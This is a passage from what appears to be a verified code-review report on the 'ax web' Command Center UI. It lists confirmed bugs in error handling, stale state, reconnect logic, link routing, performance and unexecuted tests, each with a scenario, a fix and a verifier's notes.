- **Verifier:** Rows really can share an id. ax-global-db/src/policy.rs:45-66 drops a global row only when it belongs to the home project (`home && local_ids.contains`). Copies of the same id from other projects are appended after the local rows with rowKey `gr:{pid}:{id}`, and resolveOpenTarget (lib/policySelection.ts:62) exists to handle exactly that case. At PolicyRules.tsx:274, `new Map(visible.map(r => [r.id, r]))` therefore keeps the last row per id, which is usually the global copy. PolicyCalmList passes only `id` to the handlers (lines 746-802), so onDelete on the project row looks up the global row and calls `deletePolicyCopy('rule', id, r.projectId)`. Edit and open also resolve to the wrong origin. toggleEnabled (line 363) and toggleItemStorage (line 433) patch every row with `r.id === id`. The confirm text ('from global.db?') is the only cue the user gets, and it is easy to miss.

#### I088. A failed config load leaves DEFAULT_CONFIG in state and the page can PUT it over ship.toml

`crates/ax-web/web-ui/src/pages/Settings.tsx:181` · important · correctness · effort M · **CONFIRMED**

- **Problem:** When `fetchShipConfig()` fails, the catch sets `configLoaded` true while `config` is still DEFAULT_CONFIG. `saveShipConfig` PUTs the whole object. The 'Show Savings page' toggle and the 'Save settings' button are not gated on a successful load (several inputs are only `disabled={!!busy}`), and `setUiSavings`/`setUiTimezone` save the entire `config`. SonarQube.tsx has the same pattern (catch at line 360, `setSonarEnabled` at 395, `saveShipConfig(config)` in regenerateToken/setupSonar).
- **Scenario:** GET /api/ship/config fails once (server restarting). The page shows an error toast but stays interactive. The user flips 'Show Savings page': the PUT body is the built-in defaults, replacing target branch, Azure DevOps org/project/repo, sonar settings and reviewers. The same toggles also silently persist half-typed edits from the Command Center form.
- **Fix:** Track load success separately from 'load finished' and disable every control that saves while the config is not loaded. For the single-field toggles, send a partial update (or re-fetch and merge) instead of the whole in-memory config.
- **Verifier:** On a failed load, the catch at Settings.tsx:181-185 sets `configLoaded` to true while `config` is still DEFAULT_CONFIG, so even the inputs gated on `!configLoaded` become active. setUiSavings (lines 195-204) PUTs `{...config, ui}`. ship.rs handle_put_config (line 279) replaces the whole config through `daemon.set_config(config)`. validate_config_change rejects only sonar host/container/runtime changes while a container exists, and web_port changes. The default web_port of 7070 matches the usual port, so the PUT of defaults succeeds and overwrites target_branch, sonar settings and reviewers. The SonarQube.tsx part was not separately verified.

#### I089. 'All documents' view discards unsaved edits without warning

`crates/ax-web/web-ui/src/pages/Specs.tsx:329` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `openWorkspaceDoc`, `switchTab` and `selectView` refuse to proceed while `dirty`, but `openSpec` (row click), `closeBlade` (close button, Escape, and any pointerdown outside the blade) and the popstate handler have no dirty check. `loadRevisions` then calls `showVersion(..., false)`, which overwrites `draftText` and clears `dirty`; `closeBlade` clears revisions.
- **Scenario:** In 'All documents' the user edits a spec in the blade, then clicks the search box or a filter button outside the blade (or presses Escape, or clicks another row). The blade closes or reloads and the typed draft is gone, with no prompt.
- **Fix:** Apply the same dirty guard in `openSpec`, `closeBlade` and the outside-pointer/Escape handler (show the existing 'Discard or save unsaved changes' notice or a confirm modal).
- **Verifier:** closeBlade (Specs.tsx:310-327) has no dirty check and clears revisions and dirty. In documents view, an Escape key or any pointerdown outside `.specs-blade, .specs-page .page-item, .ax-modal, .settings-select-menu` calls closeBlade (lines 378-395), and that includes the search box and the filter buttons. openSpec (line 329) has no dirty guard either: it calls loadRevisions, whose showVersion(..., false) overwrites draftText and sets dirty to false. The popstate handler (lines 356-374) behaves the same way. Only switchTab, selectView, openWorkspaceDoc and the plan crumb check dirty.

#### I090. One failed background session check unmounts the whole app

`crates/ax-web/web-ui/src/components/AuthGate.tsx:25` · important · reliability · effort S · **CONFIRMED**

- **Problem:** inspect() runs every 30 s and on visibility change while mode is 'open'. Any thrown fetch (network blip, server restart) or any non-401 non-ok status sets mode to 'error', which replaces `children` with the error page. All page state below AuthGate is destroyed, and there is no automatic retry in 'error' mode.
- **Scenario:** The user is editing a rule body when `ax web` restarts for an upgrade (or the laptop wakes from sleep before the network is back). The 30 s poll fails once, the app is replaced by 'Authentication unavailable', and the unsaved edit is gone even after Retry.
- **Fix:** While already 'open', treat transport errors and 5xx as transient: keep children mounted, show a non-blocking banner and retry with backoff. Only switch to 'login' on a definite 401.
- **Verifier:** AuthGate.tsx:32-38 re-runs inspect() every 30 s and on visibilitychange while mode is 'open'. inspect() sets mode 'error' on any thrown fetch or JSON parse failure (checkedJson calls response.json() before checking ok), and on any non-401 non-ok session status (line 25). Line 63 then renders the error page instead of children, which unmounts all app state. The 30 s interval only runs in 'open' mode, so recovery needs a manual Retry, and unsaved edits are already lost by then.

#### I091. Project switcher stays disabled forever if the switch request throws

`crates/ax-web/web-ui/src/components/LoggingProjectSwitch.tsx:88` · important · reliability · effort S · **CONFIRMED**

- **Problem:** doSwitch sets busy, awaits switchWorkspace and only then clears busy. switchWorkspace (workspaceApi.ts) does a bare fetch + res.json() with no try/catch, so a network error or a non-JSON error body rejects and `setBusy(false)` is never reached. refresh() is also called with `void` and has no catch.
- **Scenario:** Click another project while the server is restarting. The fetch rejects, the trigger button and every row stay disabled, no error is shown, and the only recovery is a page reload.
- **Fix:** Wrap the body of doSwitch in try/catch/finally (set err in catch, clear busy in finally) and catch errors from refresh().
- **Verifier:** In doSwitch (LoggingProjectSwitch.tsx:86-89), setBusy(true) runs, then `await switchWorkspace(...)`, then setBusy(false), with no try/finally. switchWorkspace (workspaceApi.ts:50-66) is a bare fetch followed by `return res.json()`, so a network error or a non-JSON body rejects. busy then stays true, every row stays disabled={busy}, and no error is shown, because onClick uses `void doSwitch` and swallows the rejection.

#### I092. Auto-load of older history retries in a tight loop when the chunk request fails

`crates/ax-web/web-ui/src/components/McpTraceLive.tsx:867` · important · reliability · effort S · **CONFIRMED**

- **Problem:** The effect at 867-872 calls loadOlderDay when entries is empty and loadingHistory is false. loadOlderDay (838-862) returns without changing historyExhausted or oldestLoadedDay when `res.ok` is false, and swallows thrown errors; `finally` sets loadingHistory back to false, which re-triggers the effect immediately. fetchMcpTraceChunk does not check the HTTP status either.
- **Scenario:** Today's log is empty and /api chunk endpoint answers `{ok:false}` or a 500 with a non-JSON body while the SSE stream is healthy. The page issues chunk requests back to back with no delay for as long as it stays open.
- **Fix:** On a failed or not-ok chunk, record an error state (or set historyExhausted) and stop; let the existing 'Show previous day' button retry. Add a backoff if automatic retry is wanted.
- **Verifier:** In loadOlderDayRef (McpTraceLive.tsx ~838-861), a response with !res.ok returns without setting historyExhausted or changing oldestLoadedDay. catch(() => {}) swallows errors, and finally sets loadingHistory to false. The auto-load effect (~867-872) depends on loadingHistory, so with entries empty, live and caughtUp it calls loadOlderDay again at once. fetchMcpTraceChunk (lib/mcpTrace.ts:775-790) never checks r.ok, and a non-JSON 500 makes r.json() throw, which also lands in the swallowed catch. Requests repeat back to back with no backoff.

#### I093. Project browser has no error handling around workspace requests

`crates/ax-web/web-ui/src/components/ProjectBrowserModal.tsx:101` · important · reliability · effort S · **CONFIRMED**

- **Problem:** `doSwitch`, `doMkdir`, `doInit`, the mount effect and `loadBrowse` all await workspaceApi helpers that reject on a network error or non-JSON body, with no try/catch. `doInit` additionally only clears `busy` inside the `done` event; `streamWorkspaceInit` returns silently when the stream ends without a `done` frame. WorkspacePicker.tsx has the same three functions with the same gaps.
- **Scenario:** Click 'Initialize (ax init)' and the server restarts or the stream is cut before `done`. `busy` stays 'init', every control in the modal is disabled, and the only way out is the close button.
- **Fix:** Use try/catch/finally in each action so `busy` is always cleared and the error is shown. In `doInit`, clear `busy` after `await streamWorkspaceInit(...)` when no `done` event arrived.
- **Verifier:** In ProjectBrowserModal.tsx, `doSwitch` (101-122), `doMkdir`, `doInit` (137-149), `loadBrowse` (50-64) and the mount effect all await the bare-fetch helpers without try/catch. `doInit` clears `busy` only inside the `done` event. `streamWorkspaceInit` (workspaceApi.ts 131-166) sends a synthetic `done` only on a non-OK status. When the stream ends with no `done` frame it just breaks, and a mid-stream reader error rejects. Either way `busy` stays 'init', and every control is `disabled={!!busy}` except the close button.

#### I094. Purge dialog locks up when a request rejects

`crates/ax-web/web-ui/src/components/ProjectPurgeModal.tsx:76` · important · reliability · effort S · **CONFIRMED**

- **Problem:** `purgeWorkspace`, `switchWorkspace` and `fetchPurgePlan` in workspaceApi.ts do a bare `fetch` + `res.json()` and reject on a network error or a non-JSON reply. `confirm()` has no try/catch, so `setBusy(false)` is never reached; the load effect (line 45) has no `.catch`, so `loading` stays true. This matters here because purging the open project's database closes the server's connection mid-flight.
- **Scenario:** Remove the database of the currently open project and the server answers with a 500 HTML page or drops the connection. The dialog stays on 'Removing...' with Cancel and Remove disabled, no error is shown, and the follow-up switch to another project never runs.
- **Fix:** Wrap `confirm()` in try/catch/finally that sets an error and clears `busy`; add `.catch` to the plan load that sets `loadError` and clears `loading`. Better: make the workspaceApi helpers return `{ok:false,error}` instead of throwing.
- **Verifier:** In workspaceApi.ts, `purgeWorkspace` (92-110), `switchWorkspace` (50-66) and `fetchPurgePlan` (78-90) are bare `fetch` + `res.json()`. They reject on a network failure or a non-JSON body. In ProjectPurgeModal.tsx, `confirm()` (72-93) has no try/catch, so `setBusy(false)` at line 77 never runs when line 76 rejects. The load effect (45-57) has no `.catch`, so `loading` stays true. Line 81 is also unguarded, so a rejection there skips `onDone()`. The note that the server drops the connection mid-flight was not verified, but the lock-up holds for any rejection.

#### I095. One failed status poll abandons a browser sign-in that is still pending on the server

`crates/ax-web/web-ui/src/components/RemoteMcpSettingsSection.tsx:49` · important · reliability · effort S · **CONFIRMED**

- **Problem:** The 1s poll treats any thrown error as final: it sets the error, clears `attempt` and clears `busy`. `request()` throws on a network blip and also when a proxy returns a non-JSON body (`response.json()`). The server-side attempt keeps running, but the UI no longer has its id, so 'Cancel sign-in' disappears and the completed login is never picked up. The interval also has no in-flight guard, so slow responses overlap.
- **Scenario:** Start 'Connect with browser', and while authorizing in the other tab the Command Center tab is throttled or one poll times out. The page shows a fetch error and the idle button; finishing the authorization has no visible effect until a manual reload.
- **Fix:** Tolerate transient failures (keep polling, give up only after N consecutive errors or on a 404/410 for the attempt), skip a tick while a poll is in flight, and reload connections when the attempt is dropped.
- **Verifier:** `request()` (lines 7-16) calls `response.json()` before checking status, so it throws on a non-JSON body as well as on a network error. In the poll at lines 41-51, the catch clears `attempt` and `busy` after one failure. This removes 'Cancel sign-in' (line 109) and stops the effect, so a later completed login is never picked up. The async `setInterval` callback has no in-flight guard, so slow requests overlap.

#### I096. Reconnect counter resets on every open, so a failing PTY reconnects forever

`crates/ax-web/web-ui/src/components/agent/AgentPtyTerminal.tsx:59` · important · reliability · effort S · **CONFIRMED**

- **Problem:** `retries` is set to 0 in `ws.onopen`. `MAX_RETRIES` therefore only limits connections that never open. If the server accepts the WebSocket and then closes it (CLI missing, spawn error, auth failure reported as a `t:'e'` frame), every cycle is open -> reset -> close -> retry after 1s.
- **Scenario:** Select an external agent whose CLI exits immediately. The terminal prints 'Disconnected - reconnecting in 1s (1/5)' every second indefinitely, and each attempt asks the server to spawn another PTY process.
- **Fix:** Reset `retries` only after the connection has stayed up for some seconds or after the first output frame, and stop retrying when the server sent an error frame before closing.
- **Verifier:** AgentPtyTerminal.tsx:58-59 sets `retries = 0` in `onopen`, so MAX_RETRIES only limits sockets that never open. On the server, agent_pty.rs:52 upgrades first (`ws.on_upgrade`). handle_pty_socket then sends `{"t":"e",...}` and returns on its error paths (lines 83-90, 103-106, 111-116), which closes the socket after it opened. Every cycle therefore goes open, reset, close, retry with delay 2^0 = 1s, showing (1/5), forever. Each reconnect is a new PTY spawn attempt.

#### I097. Chat send and profile changes fail silently on a rejected request

`crates/ax-web/web-ui/src/components/agent/AgentTerminal.tsx:199` · important · reliability · effort S · **CONFIRMED**

- **Problem:** `onSend` wraps `streamAgentChat` in try/finally with no catch. A rejected fetch or a stream read error becomes an unhandled rejection from `void onSend()`; the user sees the '...' placeholder turn into an empty assistant line. `onProfileChange` (line 280) ignores the `{ok,error}` result of `setActiveProfile` and always prints 'Switched profile'. The AbortController is never aborted on unmount, and there is no Stop control. ProfileEditor.save (ProfileEditor.tsx line 36) has the same gap and leaves `saving` true forever on a rejection.
- **Scenario:** The ax web server is restarted while a reply is streaming. The turn ends with no text and no error; the next attempt to change the profile reports success although the PUT failed.
- **Fix:** Add a catch that appends a system line with the error (ignoring AbortError), check `res.ok` in `onProfileChange`, abort the controller in an unmount cleanup, and use try/finally in ProfileEditor.save.
- **Verifier:** `onSend` (lines 199-275) uses try/finally with no catch. `streamAgentChat` (agentApi.ts:177-200) handles only `!res.ok`. A rejected fetch or a `readSse` error propagates to `void onSend()` as an unhandled rejection, and the assistant line stays empty. `onProfileChange` (lines 278-283) ignores the `{ok,error}` result of `setActiveProfile` (agentApi.ts:231-238) and always prints 'Switched profile'. `abortRef` is only aborted at the start of the next send (line 195): nothing aborts it on unmount, and there is no Stop control. ProfileEditor.save sets `saving` to true and awaits `updateAgentProfile` with no try, so a rejection leaves `saving` true. One detail in the scenario is off: with the server down, the profile PUT rejects and throws before the success line is printed; the false 'Switched' message appears when the server returns ok:false.

#### I098. A failed background refresh blanks the whole Savings dashboard

`crates/ax-web/web-ui/src/pages/Savings.tsx:836` · important · reliability · effort S · **CONFIRMED**

- **Problem:** `load(true)` is called on every `usage` live event. Its catch block runs `setData(null)` regardless of `quiet`, and the dashboard renders only when `data` is set.
- **Scenario:** The page is open while an agent works. One live-triggered `fetchSavings` fails (server busy, restart, timeout). All charts and tables disappear and only an error toast remains until the next successful event or a manual period change. The open call-detail blade is unmounted too.
- **Fix:** Keep the previous `data` when a quiet refresh fails (only clear it on a user-initiated load), and ignore responses that are older than the latest request.
- **Verifier:** useLive('usage', () => void load(true)) (Savings.tsx:846) runs a quiet reload on every usage event. The catch (lines 834-836) calls `setData(null)` whether or not the load is quiet. The dashboard renders only under `{data && (...)}` (line 973), so a single failed background fetch removes every chart and table and leaves only the error. With loading false and data null, not even the loading placeholder shows.

#### I099. Trace buffer is unbounded and every row is rendered and recomputed per incoming line

`crates/ax-web/web-ui/src/components/McpTraceLive.tsx:700` · important · performance · effort L · **CONFIRMED**

- **Problem:** `setEntries((prev) => [...prev, ...batch])` never trims. Each new line copies the array and re-runs filterTraceEntries, reverse, groupBySessionThenTurn, entryIndexById, traceGroupLinks, textPayloadCount, dateOptions, toolOptions, kindCounts and computeMcpTraceStats over all entries, then re-renders one ItemRow per entry (no windowing). The keydown/mousedown effect (line 1032) is also torn down and re-added per line because it depends on entries.
- **Scenario:** A Logging tab left open during a long agent session (plus older days loaded by scrolling) reaches tens of thousands of lines. Each further line costs O(n) work and a full list render; the tab gets slower and memory grows until reload.
- **Fix:** Cap the buffer (for example keep the newest N thousand and mark history as trimmed), batch live lines per animation frame, and virtualize the row list. Read entries through a ref in the key handler so it is not re-registered per line.
- **Verifier:** ingestLines does setEntries((prev) => [...prev, ...batch]) (~line 700). Older-day loads prepend in the same way (setEntries((e) => [...older, ...e])). No cap, trim or virtualization exists in the file (grep found no MAX_ or slice(-) on entries). The stats/counts/selected memos depend on entries and rerun over the whole array on every line. The keydown/mousedown effect lists entries, visibleEntries and displayEntries as dependencies (~1032-1044), so it is torn down and re-added on every line. This is a growth and performance cost, not a correctness bug.

#### I100. Two test files in this chunk are never executed

`crates/ax-web/web-ui/src/components/ui/NewArrivalPill.test.ts:1` · important · tests · effort S · **CONFIRMED**

- **Problem:** `NewArrivalPill.test.ts` imports from `vitest`, but vitest is not in package.json, package-lock.json or node_modules, and the `test` script is an explicit `node --test` file list that does not include it. `projectSwitchChrome.test.ts` uses node:test but is also missing from that list. tsconfig excludes `*.test.ts`, so the build does not notice either.
- **Scenario:** Someone changes `nextPending` so history batches are counted. `npm test` and CI stay green because the test that covers it cannot be loaded.
- **Fix:** Port NewArrivalPill.test.ts to node:test/assert like the others and add both files to the `test` script, or replace the hand-kept list with a glob (`node --test "src/**/*.test.ts"`) so new tests are picked up automatically.
- **Verifier:** The finding holds on every point. In crates/ax-web/web-ui/package.json, line 12, the `test` script is an explicit list of files for `node --experimental-strip-types --test`, and neither src/components/ui/NewArrivalPill.test.ts nor src/components/projectSwitchChrome.test.ts is in it. NewArrivalPill.test.ts imports `describe, expect, it` from 'vitest', but vitest appears zero times in package.json and package-lock.json, and node_modules/vitest does not exist. So the file cannot run under any configured runner. projectSwitchChrome.test.ts is a valid node:test file (it imports `test from 'node:test'`), but it is also missing from the list. tsconfig.json line 20 excludes src/**/*.test.ts, so the type-check and build do not catch either file. CI runs `npm test` in ci.yml, deploy-site.yml and release.yml, which uses this same file list. A regression in `nextPending` or `arrivalLabel`, or in projectSwitchChrome, would therefore pass CI. The severity of important is fair for a silent gap in test coverage.

#### I101. One 17,103-line global stylesheet holds every page's styles, with late override layers

`crates/ax-web/web-ui/src/index.css:1` · important · maintainability · effort L · **CONFIRMED**

- **Problem:** All pages (settings, policy, logging, savings, specs, replication, files, ship, sonar) share one unlayered global file. Later sections re-declare earlier selectors to restyle them ('Global Open-project mint chrome' at 15132 re-declares .page-item:hover, .page-item--selected, .page-item-badge, .page-filter-bar first defined around 8338-8404 and 7815; .sidebar-logo at 2059 and again at 16645; .memory-vault-list rules at 8414-8460 and again at 15927-15937), and 53 !important declarations are used to win. Correct rendering depends on source order across 15,000 lines. The file also mixes expanded and minified one-line styles (16377 onward).
- **Scenario:** Moving or deleting the block at 8338 changes nothing visible because 15133 wins; a developer who edits the first definition of .page-item--selected sees no effect and adds another override or !important further down.
- **Fix:** Split into per-area files (shell, lists, settings, policy, logging, savings, specs, replication) imported from main.tsx in a fixed order, or wrap them in @layer base/components/pages/overrides; fold the 15132 override block back into the original rules.
- **Verifier:** index.css has 17,103 lines, 53 `!important` declarations and no @layer. `.page-item--selected` is declared at 8340 and again at 15136 under 'Global Open-project mint chrome'. `.sidebar-logo` is declared at 2059 and again, minified, at 16645-16654. Correct rendering therefore depends on source order across the file, as the finding describes.


### Command Center UI (lib, state, API) (9)

#### I102. streamGraph swallows failures into an unhandled rejection; Graph page loads forever

`crates/ax-web/web-ui/src/api.ts:537` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The async IIFE rethrows any non-abort error with no consumer, and GraphStreamHandlers has no onError. The fallback `fetchGraph(params)` (line 498) is not tied to the AbortController, so its handlers fire after abort. A stream that closes without a `done` event never calls onDone.
- **Scenario:** /api/graph/stream returns 500 and the fallback /api/graph also fails, or the connection drops mid-stream. Graph.tsx:467 has set loading=true and passes only onMeta/onNodes/onEdges/onDone, so the spinner never clears and no error is shown; the console logs an unhandled promise rejection. Separately, the user switches origin while the fallback is in flight: the old payload's nodes are added to the new graph.
- **Fix:** Add `onError` to the handlers and call it in the catch. Call onDone when the reader finishes without a `done` event. Pass `ctrl.signal` to the fallback fetch and check `ctrl.signal.aborted` before invoking handlers. Handle onError in Graph.tsx with setError and setLoading(false).
- **Verifier:** api.ts:536-538 rethrows any non-abort error from an async IIFE that has no consumer, so it surfaces as an unhandled rejection. GraphStreamHandlers (467-472) has no onError. The fallback fetchGraph(params) at line 498 gets no signal, so its handlers run even after abort. If the reader finishes without a 'done' event (514-516), onDone is never called. Graph.tsx:464-490 sets loading=true and clears it only in onDone, and passes no error path, so on failure the spinner stays and no error is shown.

#### I103. Extra frontmatter properties change type or disappear when any property is edited

`crates/ax-web/web-ui/src/lib/policyProperties.ts:96` · important · correctness · effort M · **CONFIRMED**

- **Problem:** draftsFromProperties/propertiesFromDrafts is not a lossless round trip, and PolicyPropertiesEditor re-serializes all rows as soon as one row is touched. (1) A null value becomes kind 'text' with text '' (lines 50-64) and is dropped at line 120. (2) A list of numbers or booleans is turned into strings (line 61 / 114): [1,2] is saved as ['1','2']; list items that contain a comma are split in two. (3) A number row with non-numeric or empty text is silently dropped (lines 107-109) with no validation message. (4) A string value that happens to start with '{' and parses as JSON is saved back as an object (line 85-88). (5) Two rows with the same key silently keep only the last one. (6) An empty list is dropped (line 115) although [] and 'absent' can differ.
- **Scenario:** A skill has frontmatter `ports: [8080, 9090]` and `owner: null`. The user adds an unrelated property `team: core` in the Properties dialog and saves. The stored frontmatter now has ports: ['8080','9090'] and owner is gone. Or: the user types `1O` (letter O) in a number field; on save the whole property is removed without any warning.
- **Fix:** Keep the original value on the draft and only re-encode a row whose text/kind the user actually changed; preserve element types for lists (parse each item with the type of the original elements, or use a JSON editor for non-string lists); keep null as an explicit kind; surface a validation error for an invalid number and for duplicate keys instead of dropping the row.
- **Verifier:** policyProperties.ts as cited: kindOf/textOf map null to text '' (dropped at line 120). Number and boolean list items are stringified (line 61) and come back as strings (line 114). Items containing a comma are split on save. A non-finite number row is dropped silently (lines 107-109). Text starting with '{' that parses as JSON is saved as an object (lines 85-88). An empty list is dropped (line 115). PolicyPropertiesEditor.commit (lines 63-68) re-serializes every draft row whenever one row is updated and emits the result. One sub-claim is overstated: the editor computes duplicateName(drafts), so a duplicate key gets a UI warning rather than being lost silently.

#### I104. Wikilinks to a memory build /memory?id=…, but the Memory page only reads ?memory=…

`crates/ax-web/web-ui/src/wikilinks.ts:132` · important · correctness · effort S · **CONFIRMED**

- **Problem:** linkHref() writes the memory id into the `id` query parameter. routes.ts parseLocation() maps `id` to ruleId and reads the memory id from `memory` (routes.ts:157,160), and pages/Memory.tsx selects a row only from parseLocation().memoryId. Nothing else in the UI reads `id` on /memory. wikilinks.test.ts:49 asserts the wrong URL ('/memory?id=a+b'), so the test locks the bug in.
- **Scenario:** A rule body contains [[memories/Use SQLite]] and the server resolves it to {kind:'memory', id:'abc'}. Clicking the link (LinkedBody interceptLinkClick), a backlink, or a memory node in PolicyGraphOverlay pushes /memory?id=abc. The Memory page opens with no memory selected.
- **Fix:** Use params.set('memory', ref.id) for the memory branch, or build all three URLs through routes.buildPath so there is one source of truth. Update the test expectation to '/memory?memory=a+b'.
- **Verifier:** wikilinks.ts:131-132 sets `id` for memory links, but lib/routes.ts:160 reads memoryId only from `memory` (buildPath at routes.ts:194 also writes `memory=`, and routes.test.ts:41 expects /memory?memory=...). pages/Memory.tsx:101 and :152 select a row only from parseLocation().memoryId. linkHref is used by LinkedBody backlinks/markdown (via wikiLinksToMarkdown at wikilinks.ts:164) and PolicyGraphOverlay.tsx:40, and interceptLinkClick pushes the href unchanged. wikilinks.test.ts:49 asserts '/memory?id=a+b', so the test locks in the wrong URL.

#### I105. pagehide closes and forgets every SSE hub; a page restored from the back/forward cache never reconnects

`crates/ax-web/web-ui/src/lib/sharedEventSource.ts:183` · important · reliability · effort S · **CONFIRMED**

- **Problem:** closeAllSharedEventSources() runs on every pagehide, sets refCount to 0, closes the EventSource and deletes the hub from the map. There is no pageshow handler. When the browser restores the page from bfcache (closing the streams is what makes it eligible), all React subscribers are still mounted but their hubs are gone, so no stream is reopened. In addition, the stale unsubscribe closures later run `hub.refCount -= 1` (now -1) and `hubs.delete(url)` unconditionally (line 177), which removes a newer hub created for the same URL by a fresh subscriber while its EventSource stays open; the next subscriber then opens a second connection, which is the socket leak this module exists to prevent.
- **Scenario:** User follows a same-tab link out of the Command Center and presses Back. The page comes back instantly from bfcache; the status bar, Logging, activity chip and every useLive() page stop updating with no error shown. Then the user navigates Logging -> Memory -> Logging: the old Logging unsubscribe deletes the map entry of the new /api/changes hub and a duplicate connection is opened.
- **Fix:** On pagehide only close the EventSource objects (keep hubs, handlers and refCount). Add a `pageshow` listener that calls ensureConnected(hub) for every hub with refCount > 0 when event.persisted is true. In the unsubscribe closure, guard with `if (hubs.get(url) === hub) hubs.delete(url)` and never let refCount go below 0.
- **Verifier:** sharedEventSource.ts:183-192: on pagehide, every hub gets refCount=0, is torn down and is removed from the map. The codebase has no pageshow or persisted handler (grep finds none). Once the page comes back from bfcache, the mounted subscribers keep their closures over the dead hubs, and nothing calls ensureConnected again, so the streams stay dead. Each stale unsubscribe then lowers the old hub's refCount to -1 and runs `hubs.delete(url)` without checking that the map still holds that same hub (line 177). That can evict a newer hub for the same URL, as long as it was created before the stale unsubscribe runs. The exact Logging->Memory->Logging order in the scenario is less certain, because React runs unmount cleanups before the new mount effects. The main defect (no reconnect after restore) holds.

#### I106. useLive never reloads after the change stream reconnects, so changes during a gap are lost

`crates/ax-web/web-ui/src/lib/useLive.ts:33` · important · reliability · effort S · **CONFIRMED**

- **Problem:** useLive subscribes only to `change` events. It passes no onOpen handler, so when /api/changes drops and is re-established (server restart after `ax upgrade`, workspace switch, laptop sleep, proxy timeout) nothing triggers reload(). Any change published while the stream was down is never seen and the page shows stale data until an unrelated later change on the same topic.
- **Scenario:** Rules page is open. The ax server restarts; during the 1-15 s reconnect backoff an agent saves a new rule. EventSource reconnects, no `change` event is replayed, the list keeps the old rows indefinitely.
- **Fix:** Pass onOpen to subscribeSharedEventSource and call fire() on every open after the first one (track a `opened` flag in the effect), so a reconnect behaves like a change on all wanted topics.
- **Verifier:** useLive.ts:33-40 subscribes with only a `change` handler and no onOpen. On the server, crates/ax-web/src/changes.rs handle_changes starts each connection with `prev: Option<...> = None`. changed_topics (line 57-60) treats a topic missing from prev as not a change, so a reconnecting client gets a silent baseline and no replay. Changes made while the stream was down are never reported, and the page stays stale until a later change on the same topic.

#### I107. E2E test appends fabricated lines to the real MCP verbose log

`crates/ax-web/web-ui/e2e/logging-text.spec.ts:39` · important · tests · effort S · **CONFIRMED**

- **Problem:** The spec asks the running server for its log path (/api/usage/mcp-trace/path) and then `fs.appendFileSync`s fake `[ax] memory remember ok` and `inbound tool=ax_preflight` lines into that file (lines 39-43 and 85). Nothing removes them. playwright.config.ts defaults baseURL to http://127.0.0.1:7070, the developer's own Command Center.
- **Scenario:** A developer runs `npm run test:e2e` with their Command Center open. Their project's .ax/mcp-verbose log gains permanent fake preflight and memory lines dated 2026-07-26 on every run and for each of the 3 Playwright projects. These lines feed Logging, MCP quality scoring and continuity fields.
- **Fix:** Serve the lines through `page.route` on /api/usage/mcp-trace/events, as logging-layout.spec.ts does, or point the test at a temp project. Never write into a path returned by a live server.
- **Verifier:** e2e/logging-text.spec.ts:31-43 and 75-85 fetch /api/usage/mcp-trace/path and fs.appendFileSync fabricated '[ax] memory remember ok' and 'inbound tool=ax_preflight' lines dated 2026-07-26 into that file. No afterEach or afterAll truncates them. playwright.config.ts:3 defaults baseURL to http://127.0.0.1:7070, and the config defines 3 projects, so a plain `npm run test:e2e` appends the lines once per project.

#### I108. Titlebar wave spec tests a component that is no longer mounted

`crates/ax-web/web-ui/e2e/titlebar-wave.spec.ts:201` · important · tests · effort S · **CONFIRMED**

- **Problem:** The spec requires `.cc-waves` to be visible, mint wave pixels in the titlebar and `--titlebar-wave-h` of 18px/16px/12px. src/edgeGlow.test.ts asserts the opposite: App.tsx never imports HeaderWaves and `--titlebar-wave-h` is only ever 0px. components/HeaderWaves.tsx has no importer left.
- **Scenario:** All 4 tests in the 274-line file fail on every run against the current UI. Nobody notices because CI does not run it.
- **Fix:** Delete titlebar-wave.spec.ts together with the dead HeaderWaves component and its CSS, or restore the feature. Keep one of the two contradictory test files.
- **Verifier:** titlebar-wave.spec.ts:201 asserts that `.cc-waves` is visible, and line 245 expects `.cc-waves__motion`. The only place that renders `.cc-waves` is src/components/HeaderWaves.tsx; index.css holds just its styles. grep finds no importer of HeaderWaves; the only other mention is edgeGlow.test.ts:10-18, which asserts that App does not import HeaderWaves and that `--titlebar-wave-h` is only ever 0px. The tests that check the waves (via measure or `.cc-waves__motion`) therefore cannot pass against the current UI, and CI does not run this spec.

#### I109. Most unit tests in this chunk are never executed by npm test or CI

`crates/ax-web/web-ui/src/lib/linkPicker.test.ts:1` · important · tests · effort S · **CONFIRMED**

- **Problem:** package.json:12 runs `node --test` with a hand-written list of 18 files. Of the unit tests in this chunk only continuity, hierarchyList, manifestAuthority and mcpTrace are on it. connectionTransfer, edgeGlow, gitShare, greenVesselIntro, ideInstall, autoGroup, calmRows, columnFit, columnModel, graphObsidian, linkPicker, live, loggingPresentation, nav and navigation-retirement tests are not. CI (.github/workflows/ci.yml:131-132) does not call `npm test` for ax-web/web-ui at all; it runs only src/lib/themes.test.ts.
- **Scenario:** Someone changes fitWidths, parseConnectionDetails (a security-relevant validator) or searchLinkTargets and breaks a tested behaviour. `npm test` and CI stay green because the test file is not on the list.
- **Fix:** Replace the explicit list with a glob (`node --experimental-strip-types --test "src/**/*.test.ts"`) and run `npm test` in the frontend CI job. Fix or delete whatever then fails.
- **Verifier:** package.json:12 `test` runs node --test on a fixed list of 18 files. In src/lib that list holds continuity, hierarchyList, manifestAuthority and mcpTrace, plus policyBodyView, traceIds, unifiedDiff, specSort, specSession, replayScorecard and specWorkspace. linkPicker, columnFit, live, nav, loggingPresentation, autoGroup, calmRows, columnModel and graphObsidian are not on it, and neither are src/connectionTransfer, edgeGlow, gitShare, greenVesselIntro or ideInstall. ci.yml:133 runs only src/lib/themes.test.ts for ax-web/web-ui and never calls `npm test`. command-center-auth.yml runs only Playwright specs.

#### I110. The most stateful modules in this chunk have no tests

`crates/ax-web/web-ui/src/lib/sharedEventSource.ts:114` · important · tests · effort M · **CONFIRMED**

- **Problem:** sharedEventSource.ts (ref counting, generation guard, reconnect backoff, native listener rebinding, pagehide) has no test file, and neither do useLive.ts, pipelineState.ts (263 lines of log parsing), symbolTree.ts, pathDisplay.ts, timeZone.ts, logFormat.ts, sourceHighlight.ts, skillGroups.ts and instantMs in memoryHeadline.ts. routes.test.ts covers only three navigateRoute cases; parseLocation, buildPath for the other pages and migrateLegacyHash are untested. The defects reported here in sharedEventSource, logFormat and symbolTree all sit in untested code.
- **Scenario:** A change to tearDownEs or to the onerror branch (for example forgetting to clear nativeListeners) silently stops events after the first reconnect; nothing in the suite would notice.
